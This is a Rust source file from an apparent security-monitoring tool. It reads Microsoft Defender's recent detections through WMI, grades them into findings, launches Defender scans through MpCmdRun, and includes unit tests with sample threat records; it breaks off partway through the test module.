//! Microsoft Defender integration (Windows). Al-Khandaq never registers
//! with Windows Security Center (that would switch Defender to passive), so
//! on Windows Defender blocks before run and Al-Khandaq orchestrates it and
//! scans as a second opinion:
//!
//! - `av.defender.detections`: Defender's recent detections as findings.
//! - Controlled folder access and network protection are checked by
//!   `os.defender.cfa` / `os.defender.network_protection` (khandaq-os) and
//!   fixed through the catalogue settings `win.defender_cfa` /
//!   `win.defender_network_protection`.
//! - `av.defender.scan` (quick), `.scan.full`, `.scan.path` (custom),
//!   `.scan.offline` (Microsoft Defender Offline, restarts the computer).
//!   Signature updates are the agent's `os.defender.update_signatures`.
//! - [`second_opinion`]: Defender's verdict on one of our detections.

use std::collections::BTreeMap;
use std::path::PathBuf;
use std::time::Duration;

use khandaq_core::{
    Action, ActionMeta, ActionOutcome, ActionPlan, Check, CheckContext, CheckError, CheckMeta, Domain, Finding, ItemOutcome, OutcomeStatus,
    PlanItem, Progress, Severity, Status, Targets,
};
use khandaq_time::UtcTimestamp;

/// How far back detections are reported.
pub const LOOKBACK_DAYS: i64 = 30;
/// How long a threat Defender removed (or blocked) before it ever ran stays
/// on the report: it is a note, not a standing risk.
pub const REMOVED_EXPIRE_DAYS: i64 = 7;
/// A threat that ran and was then handled keeps its own severity for this
/// many days, then drops to Medium: Defender dealt with it and nothing has
/// come back since.
pub const RAN_DECAY_DAYS: i64 = 7;

/// An AMSI resource (`amsi:_C:\x.ps1`). AMSI scans a script as it starts,
/// so Defender reports `did_execute` for every script it stopped: when the
/// detection was quarantined, removed, cleaned or blocked, the script was
/// blocked, not run.
fn is_amsi(r: &str) -> bool {
    r.get(..5).is_some_and(|p| p.eq_ignore_ascii_case("amsi:"))
}

/// The thing a resource names, for grouping detections of one script or
/// file: the path without its `file:_`/`amsi:_` prefix, drive letter or
/// `\Device\HarddiskVolumeN`, in lower case. `None` for command lines and
/// resources that name no path.
fn resource_key(r: &str) -> Option<String> {
    let lower = r.to_ascii_lowercase();
    let rest = ["file:_", "amsi:_", "file:", "amsi:"].iter().find_map(|p| lower.strip_prefix(p))?;
    let rest = rest.split(['\r', '\n']).next().unwrap_or("").split("->").next().unwrap_or("").trim();
    let rest = if let Some(dev) = rest.strip_prefix(r"\device\harddiskvolume") {
        dev.trim_start_matches(|c: char| c.is_ascii_digit())
    } else if rest.len() > 2 && rest.as_bytes()[1] == b':' {
        &rest[2..]
    } else {
        rest
    };
    (rest.contains('\\') || rest.contains('/')).then(|| rest.replace('/', "\\"))
}

/// The industry's harmless anti-virus test file (`Virus:DOS/EICAR_Test_File`
/// in Defender's naming); developers and testers meet it all the time.
pub fn is_test_file(name: &str) -> bool {
    let name = name.to_ascii_lowercase();
    name.contains("/eicar") || name.contains(":eicar") || name.starts_with("eicar")
}

/// One row of `MSFT_MpThreat` joined with its `MSFT_MpThreatDetection` rows.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Threat {
    pub id: String,
    pub name: String,
    /// `SeverityID`: 1 low, 2 moderate, 4 high, 5 severe.
    pub severity_id: u32,
    pub is_active: bool,
    pub did_execute: bool,
    pub detections: Vec<ThreatDetection>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ThreatDetection {
    pub resources: Vec<String>,
    pub detected_at: Option<UtcTimestamp>,
    /// `ThreatStatusID`: 1 detected, 2 cleaned, 3 quarantined, 4 removed,
    /// 5 allowed, 6 blocked, 102.. failures.
    pub status_id: u32,
    pub process: Option<String>,
    pub user: Option<String>,
}

pub fn severity(id: u32) -> Severity {
    match id {
        5 => Severity::Critical,
        4 => Severity::High,
        2 => Severity::Medium,
        1 => Severity::Low,
        _ => Severity::Medium,
    }
}

pub fn status_text(id: u32) -> &'static str {
    match id {
        1 => "detected, no action yet",
        2 => "cleaned",
        3 => "quarantined",
        4 => "removed",
        5 => "allowed by a user",
        6 => "blocked",
        102 => "quarantine failed",
        103 => "removal failed",
        104 => "allow failed",
        105 => "abandoned",
        107 => "block failed",
        _ => "unknown",
    }
}

/// Longest threat name, path or program name shown in a summary.
const MAX_NAME: usize = 200;
/// Resources kept as evidence.
const MAX_RESOURCES: usize = 20;

/// A short readable form of one Defender resource. A file is its path
/// (`file:_C:\x.exe` becomes `C:\x.exe`); a command line (`CmdLine:_bash -c
/// "..."`, which can run to many kilobytes of heredoc) is only the program
/// that ran it, "bash command line"; anything else is cut short.
pub fn describe_resource(r: &str) -> String {
    let lower = r.to_ascii_lowercase();
    for prefix in ["cmdline:_", "cmdline:"] {
        if lower.starts_with(prefix) {
            let cmd = r[prefix.len()..].trim_start();
            let first = match cmd.strip_prefix('"') {
                Some(rest) => rest.split('"').next().unwrap_or(""),
                None => cmd.split_whitespace().next().unwrap_or(""),
            };
            let prog = first.rsplit(['/', '\\']).next().unwrap_or(first);
            let prog: String = prog.chars().filter(|c| !c.is_control()).take(60).collect();
            return if prog.is_empty() { "a command line".into() } else { format!("{prog} command line") };
        }
    }
    let path = if lower.starts_with("file:_") || lower.starts_with("amsi:_") { &r[6..] } else { r };
    crate::clip(path.split(['\r', '\n']).next().unwrap_or(""), MAX_NAME)
}

/// The `resources` evidence: each resource cut short, at most
/// [`MAX_RESOURCES`], the whole bounded by [`crate::MAX_EVIDENCE`].
fn resources_evidence(resources: &[String]) -> String {
    let mut parts: Vec<String> = resources.iter().take(MAX_RESOURCES).map(|r| crate::clip(r, 400)).collect();
    if resources.len() > MAX_RESOURCES {
        parts.push(format!("and {} more", resources.len() - MAX_RESOURCES));
    }
    crate::clip(&parts.join("; "), crate::MAX_EVIDENCE)
}

/// Recent Defender detections as findings:
/// - active, allowed, or remediation failed: Fail at the threat's severity;
/// - cleaned, quarantined, removed or blocked before it ever ran: a Low Warn
///   ("Defender removed X on date") that drops off after
///   [`REMOVED_EXPIRE_DAYS`];
/// - handled after it had run: Warn at the threat's severity (it did run),
///   capped at Medium after [`RAN_DECAY_DAYS`]. A handled AMSI detection
///   counts as blocked before it ran, whatever `did_execute` says;
/// - several threats on one script or file: one finding, the most serious,
///   with the other names in `also_detected`;
/// - the EICAR test file: Info, whatever happened to it;
/// - still open, but every resource is a file that no longer exists: a Warn
///   marked `file_gone=true`, Low if it never ran, High if it did (malware
///   that ran and deleted itself must not rank below malware that was
///   removed). AMSI, command-line and unknown resources have no file to check
///   and keep their severity.
#[cfg(test)]
pub fn evaluate(meta: &CheckMeta, threats: &[Threat], now: UtcTimestamp) -> Vec<Finding> {
    evaluate_with(meta, threats, now, &|_| false)
}

/// [`evaluate`] with `gone` deciding whether a file no longer exists.
pub fn evaluate_with(meta: &CheckMeta, threats: &[Threat], now: UtcTimestamp, gone: &dyn Fn(&std::path::Path) -> bool) -> Vec<Finding> {
    let since = now - khandaq_time::Duration::days(LOOKBACK_DAYS);
    let removed_since = now - khandaq_time::Duration::days(REMOVED_EXPIRE_DAYS);
    let mut out = Vec::new();
    for t in threats {
        let latest = t.detections.iter().filter(|d| d.detected_at.is_none_or(|at| at >= since)).max_by_key(|d| d.detected_at);
        let Some(d) = latest else { continue };
        let resolved = matches!(d.status_id, 2 | 3 | 4 | 6) && !t.is_active;
        // AMSI reports a blocked script as executed; a handled AMSI detection was blocked.
        let amsi_blocked = resolved && !d.resources.is_empty() && d.resources.iter().all(|r| is_amsi(r));
        let never_ran = resolved && (!t.did_execute || amsi_blocked);
        if never_ran && d.detected_at.is_some_and(|at| at < removed_since) {
            continue;
        }
        let test_file = is_test_file(&t.name);
        // Every detection of the threat, not just the latest: an older one may name a file that is still there.
        let file_gone =
            !resolved && !test_file && khandaq_core::resources::all_files_gone(t.detections.iter().flat_map(|d| &d.resources), gone);
        let status = if resolved || test_file || file_gone { Status::Warn } else { Status::Fail };
        let severity = if test_file {
            Severity::Info
        } else if file_gone && t.did_execute {
            // It ran and its file is gone: it may have deleted itself.
            Severity::High
        } else if never_ran || file_gone {
            Severity::Low
        } else if resolved && d.detected_at.is_some_and(|at| at < now - khandaq_time::Duration::days(RAN_DECAY_DAYS)) {
            // It ran, Defender handled it, and a week has passed without it coming back.
            severity(t.severity_id).min(Severity::Medium)
        } else {
            severity(t.severity_id)
        };
        let what = d.resources.first().map_or_else(|| crate::clip(&t.name, MAX_NAME), |r| describe_resource(r));
        let mut summary = match (never_ran, d.detected_at) {
            (true, Some(at)) => format!("Defender {} {} in {what} on {}", status_text(d.status_id), t.name, at.strftime("%Y-%m-%d")),
            _ => format!("Defender: {} in {what} ({})", t.name, status_text(d.status_id)),
        };
        if test_file {
            summary += "; this is the harmless anti-virus test file";
        }
        if file_gone {
            summary = format!("Defender record remains for {} but the file is gone: {what}", t.name);
            if t.did_execute {
                summary += " (it ran before the file went)";
            }
        }
        let mut f = Finding::new(meta.id, meta.domain, severity, status, summary)
            .evidence("threat", crate::clip(&t.name, MAX_NAME))
            .evidence("threat_id", crate::clip(&t.id, MAX_NAME))
            .evidence("status", status_text(d.status_id))
            .evidence("did_execute", t.did_execute)
            .evidence("resources", resources_evidence(&d.resources))
            .reference(format!(
                "https://www.microsoft.com/en-us/wdsi/threats/malware-encyclopedia-description?name={}",
                crate::clip(&t.name, MAX_NAME)
            ));
        if let Some(at) = d.detected_at {
            f = f.evidence("detected_at", at.to_rfc3339());
        }
        if let Some(p) = &d.process {
            f = f.evidence("process", crate::clip(p, crate::MAX_EVIDENCE));
        }
        if let Some(u) = &d.user {
            f = f.evidence("user", crate::clip(u, crate::MAX_EVIDENCE));
        }
        if test_file {
            f = f.evidence("test_file", "true");
        }
        if file_gone {
            f = f.evidence(khandaq_core::resources::FILE_GONE, "true").remediation("The file is no longer on disk. Clear the entry in Windows Security > Protection history. If it ran, run a full Defender scan.");
        } else if !resolved && !test_file {
            f = f.remediation(
                "Open Windows Security > Virus & threat protection > Protection history and remove the threat, then run a Defender scan.",
            );
        }
        if amsi_blocked {
            f = f.evidence("amsi_blocked", "true");
        }
        let key = t.detections.iter().flat_map(|d| &d.resources).find_map(|r| resource_key(r));
        out.push((key, f));
    }
    let mut out = group_by_resource(out);
    if out.is_empty() {
        out.push(meta.pass(format!("Defender found no threats in the last {LOOKBACK_DAYS} days")));
    }
    out
}

/// One finding per script or file: Defender often names several variants
/// (`Fleisnam.D` as AMSI blocked it, `.E` on the file) for one subject. The
/// most serious finding stays; the other threat names go into its
/// `also_detected` evidence.
fn group_by_resource(found: Vec<(Option<String>, Finding)>) -> Vec<Finding> {
    let rank = |f: &Finding| (matches!(f.status, Status::Fail), f.severity);
    let mut out: Vec<(Option<String>, Finding, Vec<String>)> = Vec::new();
    for (key, mut f) in found {
        let Some(i) = key.as_ref().and_then(|k| out.iter().position(|(k2, ..)| k2.as_ref() == Some(k))) else {
            out.push((key, f, Vec::new()));
            continue;
        };
        let (_, kept, others) = &mut out[i];
        if rank(&f) > rank(kept) {
            std::mem::swap(kept, &mut f);
        }
        for name in [f.evidence.get("threat")].into_iter().flatten().chain(f.evidence.get("also_detected")) {
            if kept.evidence.get("threat") != Some(name) && !others.contains(name) {
                others.push(name.clone());
            }
        }
    }
    out.into_iter()
        .map(
            |(_, f, others)| {
                if others.is_empty() { f } else { f.evidence("also_detected", crate::clip(&others.join("; "), crate::MAX_EVIDENCE)) }
            },
        )
        .collect()
}

pub struct DefenderDetections {
    meta: CheckMeta,
}

impl DefenderDetections {
    pub fn new() -> Self {
        Self {
            meta: CheckMeta {
                id: "av.defender.detections",
                title: "Microsoft Defender detections",
                domain: Domain::Software,
                targets: Targets::WINDOWS,
                severity: Severity::High,
                description: "Threats Microsoft Defender found in the last 30 days and whether they were dealt with.",
                requires_admin: false,
                interval: Duration::from_secs(15 * 60),
            },
        }
    }
}

impl Default for DefenderDetections {
    fn default() -> Self {
        Self::new()
    }
}

impl Check for DefenderDetections {
    fn meta(&self) -> &CheckMeta {
        &self.meta
    }

    fn run(&self, _ctx: &CheckContext) -> Result<Vec<Finding>, CheckError> {
        match live::threats() {
            Ok(Some(threats)) => Ok(evaluate_with(&self.meta, &threats, UtcTimestamp::now(), &khandaq_core::resources::file_is_gone)),
            Ok(None) => Ok(vec![self.meta.not_applicable("Microsoft Defender is not installed")]),
            Err(e) => Err(e),
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ScanKind {
    Quick,
    Full,
    Path,
    Offline,
}

/// `av.defender.scan*`: Defender scans run with MpCmdRun.exe (offline with
/// `Start-MpWDOScan`).
pub struct DefenderScan {
    meta: ActionMeta,
    kind: ScanKind,
}

impl DefenderScan {
    pub fn new() -> Self {
        Self::of(ScanKind::Quick)
    }

    pub fn of(kind: ScanKind) -> Self {
        let (id, title, description, reversible) = match kind {
            ScanKind::Quick => (
                "av.defender.scan",
                "Run a Microsoft Defender quick scan",
                "Starts a Defender quick scan with MpCmdRun.exe and waits for it to finish.",
                true,
            ),
            ScanKind::Full => (
                "av.defender.scan.full",
                "Run a Microsoft Defender full scan",
                "Starts a Defender full scan of every drive with MpCmdRun.exe. It can take hours.",
                true,
            ),
            ScanKind::Path => (
                "av.defender.scan.path",
                "Scan a folder or file with Microsoft Defender",
                "Runs a Defender custom scan of the file or folder in the `path` argument.",
                true,
            ),
            ScanKind::Offline => (
                "av.defender.scan.offline",
                "Run a Microsoft Defender Offline scan",
                "Restarts the computer into Microsoft Defender Offline, which scans before Windows starts and removes malware that hides while Windows runs.",
                false,
            ),
        };
        Self {
            meta: ActionMeta {
                id,
                title,
                domain: Domain::Software,
                targets: Targets::WINDOWS,
                description,
                requires_admin: kind != ScanKind::Quick,
                reversible,
            },
            kind,
        }
    }

    fn mp_args(&self, args: &BTreeMap<String, String>) -> Result<Vec<String>, CheckError> {
        Ok(match self.kind {
            ScanKind::Quick => vec!["-Scan".into(), "-ScanType".into(), "1".into()],
            ScanKind::Full => vec!["-Scan".into(), "-ScanType".into(), "2".into()],
            ScanKind::Path => {
                let p = custom_path(args)?;
                vec!["-Scan".into(), "-ScanType".into(), "3".into(), "-File".into(), p.display().to_string()]
            }
            ScanKind::Offline => Vec::new(),
        })
    }
}

/// The `path` argument of a custom scan: an existing absolute path.
fn custom_path(args: &BTreeMap<String, String>) -> Result<PathBuf, CheckError> {
    let p =
        args.get("path").map(|p| p.trim()).filter(|p| !p.is_empty()).ok_or_else(|| CheckError::Other("missing argument `path`".into()))?;
    let path = PathBuf::from(p);
    // path-ok: Defender's own program path, machine-wide.
    if !path.is_absolute() || !path.exists() {
        return Err(CheckError::Other(format!("{p} is not an existing full path")));
    }
    Ok(path)
}

impl Default for DefenderScan {
    fn default() -> Self {
        Self::new()
    }
}

impl Action for DefenderScan {
    fn meta(&self) -> &ActionMeta {
        &self.meta
    }

    fn plan(&self, _ctx: &CheckContext, args: &BTreeMap<String, String>) -> Result<ActionPlan, CheckError> {
        let exe = live::mpcmdrun().ok_or_else(|| CheckError::Other("MpCmdRun.exe not found; is Microsoft Defender installed?".into()))?;
        let mut warnings = Vec::new();
        let command = if self.kind == ScanKind::Offline {
            warnings.push("The computer restarts within about a minute and the scan takes around 15 minutes before Windows starts again. Save your work first.".into());
            "Start-MpWDOScan".to_string()
        } else {
            if self.kind == ScanKind::Full {
                warnings.push("A full scan can take hours and slows the machine while it runs. You can stop it at any time.".into());
            }
            format!("{} {}", exe.display(), self.mp_args(args)?.join(" "))
        };
        Ok(ActionPlan {
            action_id: self.meta.id.into(),
            args: args.clone(),
            summary: self.meta.title.into(),
            items: vec![PlanItem { name: self.meta.title.into(), from: None, to: Some(command) }],
            reboot_may_be_required: self.kind == ScanKind::Offline,
            warnings,
            planned_at: UtcTimestamp::now(),
        })
    }

    fn apply(
        &self,
        _ctx: &CheckContext,
        plan: &ActionPlan,
        approved_by: &str,
        progress: &dyn Fn(Progress),
        cancelled: &dyn Fn() -> bool,
    ) -> Result<ActionOutcome, CheckError> {
        let started_at = UtcTimestamp::now();
        let name = plan.items.first().map_or_else(|| self.meta.title.to_string(), |i| i.name.clone());
        progress(Progress { current: name.clone(), done: 0, total: 1 });
        let (status, detail) = if self.kind == ScanKind::Offline {
            match live::powershell(&["-NoProfile", "-NonInteractive", "-Command", "Start-MpWDOScan"]) {
                Ok(()) => (OutcomeStatus::Succeeded, "Microsoft Defender Offline is starting; the computer restarts shortly".to_string()),
                Err(e) => (OutcomeStatus::Failed, e),
            }
        } else {
            let exe = live::mpcmdrun().ok_or_else(|| CheckError::Other("MpCmdRun.exe not found".into()))?;
            let hours = if self.kind == ScanKind::Full { 12 } else { 3 };
            match run_mpcmdrun(&exe, &self.mp_args(&plan.args)?, Duration::from_secs(hours * 3600), cancelled)? {
                None => (OutcomeStatus::Cancelled, "stopped".to_string()),
                // 0: no threats; 2: threats found (Defender handles them), or scan errors.
                Some((0, _)) => (OutcomeStatus::Succeeded, "finished, no threats found".to_string()),
                Some((2, _)) => {
                    (OutcomeStatus::Succeeded, "finished, threats found or some items not scanned; see Defender detections".to_string())
                }
                Some((code, _)) => (OutcomeStatus::Failed, format!("MpCmdRun exited with {code}")),
            }
        };
        progress(Progress { current: name.clone(), done: 1, total: 1 });
        Ok(ActionOutcome {
            action_id: self.meta.id.into(),
            status,
            started_at,
            finished_at: UtcTimestamp::now(),
            items: vec![ItemOutcome { name, succeeded: status == OutcomeStatus::Succeeded, detail: Some(detail) }],
            reboot_required: false,
            approved_by: approved_by.into(),
        })
    }
}

/// Most of MpCmdRun's output kept; the rest is read and dropped.
const MAX_OUTPUT: u64 = 1024 * 1024;

/// Runs MpCmdRun with `args`: its exit code and output; `None` when stopped or past `limit`.
fn run_mpcmdrun(
    exe: &std::path::Path,
    args: &[String],
    limit: Duration,
    cancelled: &dyn Fn() -> bool,
) -> Result<Option<(i32, String)>, CheckError> {
    let mut child = std::process::Command::new(exe)
        .args(args)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::null())
        .spawn()?;
    // Read while it runs, so a full pipe cannot block it.
    let (tx, rx) = std::sync::mpsc::channel();
    if let Some(mut out) = child.stdout.take() {
        std::thread::spawn(move || {
            use std::io::Read;
            let mut buf = Vec::new();
            let _ = out.by_ref().take(MAX_OUTPUT).read_to_end(&mut buf);
            let _ = std::io::copy(&mut out, &mut std::io::sink());
            let _ = tx.send(buf);
        });
    }
    let deadline = std::time::Instant::now() + limit;
    loop {
        if let Some(code) = child.try_wait()? {
            // A timeout, in case something it started still holds the pipe.
            let mut out = rx.recv_timeout(Duration::from_secs(5)).unwrap_or_default();
            out.retain(|b| *b != 0); // UTF-16 output reads as ASCII
            return Ok(Some((code.code().unwrap_or(-1), String::from_utf8_lossy(&out).into_owned())));
        }
        if cancelled() || std::time::Instant::now() > deadline {
            let _ = child.kill();
            let _ = child.wait();
            return Ok(None);
        }
        std::thread::sleep(Duration::from_millis(250));
    }
}

/// Whether MpCmdRun.exe is there (Defender installed).
pub fn mpcmdrun_present() -> bool {
    live::mpcmdrun().is_some()
}

/// Whether MpCmdRun's output names a threat (`Virus:DOS/EICAR_Test_File`).
/// Threat names are the same in every language, and no Windows file name can
/// hold a `:` and a `/`.
fn names_threat(output: &str) -> bool {
    output.split_whitespace().any(|w| {
        let Some((kind, rest)) = w.split_once(':') else { return false };
        let Some((platform, name)) = rest.split_once('/') else { return false };
        let word = |s: &str| s.starts_with(|c: char| c.is_ascii_alphabetic()) && s.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
        word(kind) && word(platform) && name.starts_with(|c: char| c.is_ascii_alphanumeric())
    })
}

/// The verdict in one custom scan's exit code and output. Code 2 is a threat
/// or a scan error (a file that is gone, for one), so it counts only when the
/// output names the threat.
fn verdict(code: i32, output: &str) -> Option<bool> {
    match code {
        0 => Some(false),
        2 if names_threat(output) => Some(true),
        _ => None,
    }
}

/// Defender's verdict on one file, without letting it act:
/// `MpCmdRun -Scan -ScanType 3 -File <path> -DisableRemediation`.
/// `Some(true)` threat found, `Some(false)` clean, `None` not available.
pub fn second_opinion(path: &std::path::Path) -> Option<bool> {
    let exe = live::mpcmdrun()?;
    let args = ["-Scan", "-ScanType", "3", "-File", &path.display().to_string(), "-DisableRemediation"].map(String::from);
    match run_mpcmdrun(&exe, &args, Duration::from_secs(120), &|| false) {
        Ok(Some((code, output))) => {
            let v = verdict(code, &output);
            if v.is_none() {
                tracing::debug!("Defender second opinion on {}: no verdict, exit code {code}", path.display());
            }
            v
        }
        Ok(None) => {
            tracing::debug!("Defender second opinion on {}: timed out", path.display());
            None
        }
        Err(e) => {
            tracing::debug!("Defender second opinion on {}: {e}", path.display());
            None
        }
    }
}

/// `InstallLocation` from the registry, else `%ProgramFiles%\Windows Defender`.
pub fn mpcmdrun_in(install_location: Option<&str>, program_files: Option<&str>) -> Vec<PathBuf> {
    let mut v = Vec::new();
    if let Some(dir) = install_location.filter(|d| !d.trim().is_empty()) {
        v.push(PathBuf::from(dir.trim()).join("MpCmdRun.exe"));
    }
    if let Some(pf) = program_files {
        v.push(PathBuf::from(pf).join("Windows Defender").join("MpCmdRun.exe"));
    }
    v
}

/// What a failed connection to the Defender WMI namespace means. Without
/// the Defender service it is "not installed" (`Ok(None)`); with it, the
/// namespace should be there, so the state is unknown: an error, never
/// "not applicable".
#[cfg_attr(not(windows), allow(dead_code))]
fn namespace_unavailable(defender_installed: bool, err: &str) -> Result<Option<Vec<Threat>>, CheckError> {
    if defender_installed {
        Err(CheckError::Wmi(format!("could not open the Defender WMI namespace although Defender is installed: {err}")))
    } else {
        Ok(None)
    }
}

#[cfg(windows)]
pub(crate) mod live {
    use std::collections::HashMap;
    use std::path::PathBuf;

    use khandaq_core::CheckError;
    use khandaq_time::UtcTimestamp;
    use serde::Deserialize;

    use super::{Threat, ThreatDetection};

    const NAMESPACE: &str = r"root\Microsoft\Windows\Defender";

    #[derive(Deserialize)]
    #[serde(rename_all = "PascalCase")]
    struct ThreatRow {
        #[serde(rename = "ThreatID")]
        threat_id: wmi::Variant,
        threat_name: Option<String>,
        #[serde(rename = "SeverityID")]
        severity_id: Option<u8>,
        is_active: Option<bool>,
        did_threat_execute: Option<bool>,
    }

    #[derive(Deserialize)]
    #[serde(rename_all = "PascalCase")]
    struct DetectionRow {
        #[serde(rename = "ThreatID")]
        threat_id: wmi::Variant,
        resources: Option<Vec<String>>,
        initial_detection_time: Option<wmi::WMIDateTime>,
        #[serde(rename = "ThreatStatusID")]
        threat_status_id: Option<u8>,
        process_name: Option<String>,
        domain_user: Option<String>,
    }

    fn id(v: &wmi::Variant) -> String {
        match v {
            wmi::Variant::String(s) => s.clone(),
            wmi::Variant::UI8(n) => n.to_string(),
            wmi::Variant::I8(n) => n.to_string(),
            wmi::Variant::UI4(n) => n.to_string(),
            wmi::Variant::I4(n) => n.to_string(),
            other => format!("{other:?}"),
        }
    }

    /// `Ok(None)` when the Defender WMI namespace is missing (Defender off or replaced).
    pub fn threats() -> Result<Option<Vec<Threat>>, CheckError> {
        let con = match wmi::WMIConnection::with_namespace_path(NAMESPACE) {
            Ok(con) => con,
            Err(e) => return super::namespace_unavailable(defender_installed(), &e.to_string()),
        };
        let threats: Vec<ThreatRow> = con
            .raw_query("SELECT ThreatID, ThreatName, SeverityID, IsActive, DidThreatExecute FROM MSFT_MpThreat")
            .map_err(|e| CheckError::Wmi(format!("MSFT_MpThreat: {e}")))?;
        let detections: Vec<DetectionRow> = con
            .raw_query(
                "SELECT ThreatID, Resources, InitialDetectionTime, ThreatStatusID, ProcessName, DomainUser FROM MSFT_MpThreatDetection",
            )
            .map_err(|e| CheckError::Wmi(format!("MSFT_MpThreatDetection: {e}")))?;
        let mut by_id: HashMap<String, Vec<ThreatDetection>> = HashMap::new();
        for d in detections {
            by_id.entry(id(&d.threat_id)).or_default().push(ThreatDetection {
                resources: d.resources.unwrap_or_default(),
                detected_at: d
                    .initial_detection_time
                    .and_then(|t| UtcTimestamp::from_timestamp(t.0.timestamp(), t.0.timestamp_subsec_nanos())),
                status_id: u32::from(d.threat_status_id.unwrap_or(0)),
                process: d.process_name.filter(|p| !p.is_empty() && p != "Unknown"),
                user: d.domain_user.filter(|u| !u.is_empty()),
            });
        }
        Ok(Some(
            threats
                .into_iter()
                .map(|t| {
                    let tid = id(&t.threat_id);
                    Threat {
                        detections: by_id.remove(&tid).unwrap_or_default(),
                        id: tid,
                        name: t.threat_name.unwrap_or_else(|| "unknown threat".into()),
                        severity_id: u32::from(t.severity_id.unwrap_or(0)),
                        is_active: t.is_active.unwrap_or(false),
                        did_execute: t.did_threat_execute.unwrap_or(false),
                    }
                })
                .collect(),
        ))
    }

    fn defender_installed() -> bool {
        winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE).open_subkey(r"SYSTEM\CurrentControlSet\Services\WinDefend").is_ok()
    }

    /// Runs Windows PowerShell (by absolute path) with `args`.
    pub fn powershell(args: &[&str]) -> Result<(), String> {
        let root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
        let exe = PathBuf::from(root).join(r"System32\WindowsPowerShell\v1.0\powershell.exe");
        let out = std::process::Command::new(&exe)
            .args(args)
            .stdin(std::process::Stdio::null())
            .output()
            .map_err(|e| format!("{}: {e}", exe.display()))?;
        if out.status.success() { Ok(()) } else { Err(String::from_utf8_lossy(&out.stderr).trim().chars().take(400).collect()) }
    }

    pub fn mpcmdrun() -> Option<PathBuf> {
        let install = winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE)
            .open_subkey(r"SOFTWARE\Microsoft\Windows Defender")
            .and_then(|k| k.get_value::<String, _>("InstallLocation"))
            .ok();
        let pf = std::env::var("ProgramFiles").ok();
        super::mpcmdrun_in(install.as_deref(), pf.as_deref()).into_iter().find(|p| p.is_file()) // path-ok: Defender's program folder
    }
}

#[cfg(not(windows))]
pub(crate) mod live {
    use std::path::PathBuf;

    use khandaq_core::CheckError;

    use super::Threat;

    pub fn threats() -> Result<Option<Vec<Threat>>, CheckError> {
        Ok(None)
    }

    pub fn mpcmdrun() -> Option<PathBuf> {
        None
    }

    pub fn powershell(_args: &[&str]) -> Result<(), String> {
        Err("Windows only".into())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Re-review: any failure to open the namespace read as "Defender not installed".
    #[test]
    fn unreachable_namespace_with_defender_installed_is_an_error() {
        let err = namespace_unavailable(true, "0x80041003").unwrap_err();
        assert!(err.to_string().contains("although Defender is installed"), "{err}");
        assert!(matches!(namespace_unavailable(false, "0x8004100E"), Ok(None)));
    }

    fn det(days_ago: i64, status: u32, now: UtcTimestamp) -> ThreatDetection {
        ThreatDetection {
            resources: vec![r"file:_C:\Users\a\Downloads\setup_free.exe".into()],
            detected_at: Some(now - khandaq_time::Duration::days(days_ago)),
            status_id: status,
            process: None,
            user: Some(r"PC\a".into()),
        }
    }

    #[test]
    fn maps_threats_to_findings() {
        let now = UtcTimestamp::now();
        let meta = DefenderDetections::new().meta;
        let threats = vec![
            Threat {
                id: "1".into(),
                name: "PUA:Win32/Bundler".into(),
                severity_id: 1,
                is_active: false,
                did_execute: false,
                detections: vec![det(6, 3, now)],
            },
            Threat {
                id: "2".into(),
                name: "Trojan:Win32/Wacatac".into(),
                severity_id: 5,
                is_active: true,
                did_execute: true,
                // Another file: two threats on one file are one finding.
                detections: vec![ThreatDetection { resources: vec![r"file:_C:\Users\a\Downloads\other.exe".into()], ..det(1, 102, now) }],
            },
            Threat {
                id: "3".into(),
                name: "Old".into(),
                severity_id: 4,
                is_active: false,
                did_execute: false,
                detections: vec![det(90, 4, now)],
            },
        ];
        let f = evaluate(&meta, &threats, now);
        assert_eq!(f.len(), 2, "older than 30 days is left out");
        assert_eq!(f[0].status, Status::Warn);
        assert_eq!(f[0].severity, Severity::Low);
        assert!(f[0].summary.contains(r"C:\Users\a\Downloads\setup_free.exe"));
        assert_eq!(f[1].status, Status::Fail);
        assert_eq!(f[1].severity, Severity::Critical);
        assert_eq!(f[1].evidence["status"], "quarantine failed");
        assert_eq!(evaluate(&meta, &[], now)[0].status, Status::Pass);
    }

    fn threat(name: &str, severity_id: u32, active: bool, ran: bool, d: ThreatDetection) -> Threat {
        Threat { id: name.into(), name: name.into(), severity_id, is_active: active, did_execute: ran, detections: vec![d] }
    }

    /// Second re-review: a removed EICAR file kept the machine At risk for
    /// 30 days as a Critical Warn. A threat removed before it ran is a Low
    /// note that expires after a week; only active or failed ones stay high.
    #[test]
    fn removed_before_running_is_a_low_note_that_expires() {
        let now = UtcTimestamp::now();
        let meta = DefenderDetections::new().meta;
        let removed = evaluate(&meta, &[threat("Trojan:Win32/Wacatac", 5, false, false, det(2, 4, now))], now);
        assert_eq!((removed[0].status, removed[0].severity), (Status::Warn, Severity::Low));
        let day = (now - khandaq_time::Duration::days(2)).strftime("%Y-%m-%d");
        assert_eq!(removed[0].summary, format!(r"Defender removed Trojan:Win32/Wacatac in C:\Users\a\Downloads\setup_free.exe on {day}"));
        assert_eq!(removed[0].remediation, None);

        let expired = evaluate(&meta, &[threat("Trojan:Win32/Wacatac", 5, false, false, det(8, 6, now))], now);
        assert_eq!(expired[0].status, Status::Pass, "blocked more than 7 days ago: {}", expired[0].summary);

        let failed = evaluate(&meta, &[threat("Trojan:Win32/Wacatac", 5, false, false, det(8, 103, now))], now);
        assert_eq!((failed[0].status, failed[0].severity), (Status::Fail, Severity::Critical));
        let active = evaluate(&meta, &[threat("Trojan:Win32/Wacatac", 4, true, false, det(1, 3, now))], now);
        assert_eq!((active[0].status, active[0].severity), (Status::Fail, Severity::High));
        let ran = evaluate(&meta, &[threat("Trojan:Win32/Wacatac", 4, false, true, det(1, 3, now))], now);
        assert_eq!((ran[0].status, ran[0].severity), (Status::Warn, Severity::High), "it ran before it was removed");
    }

    /// Launch audit S1: an AMSI-blocked script (Defender says it "ran"
    /// because AMSI scans at execution) stayed a Critical Warn for 30 days,
    /// and its file variant was a second finding.
    #[test]
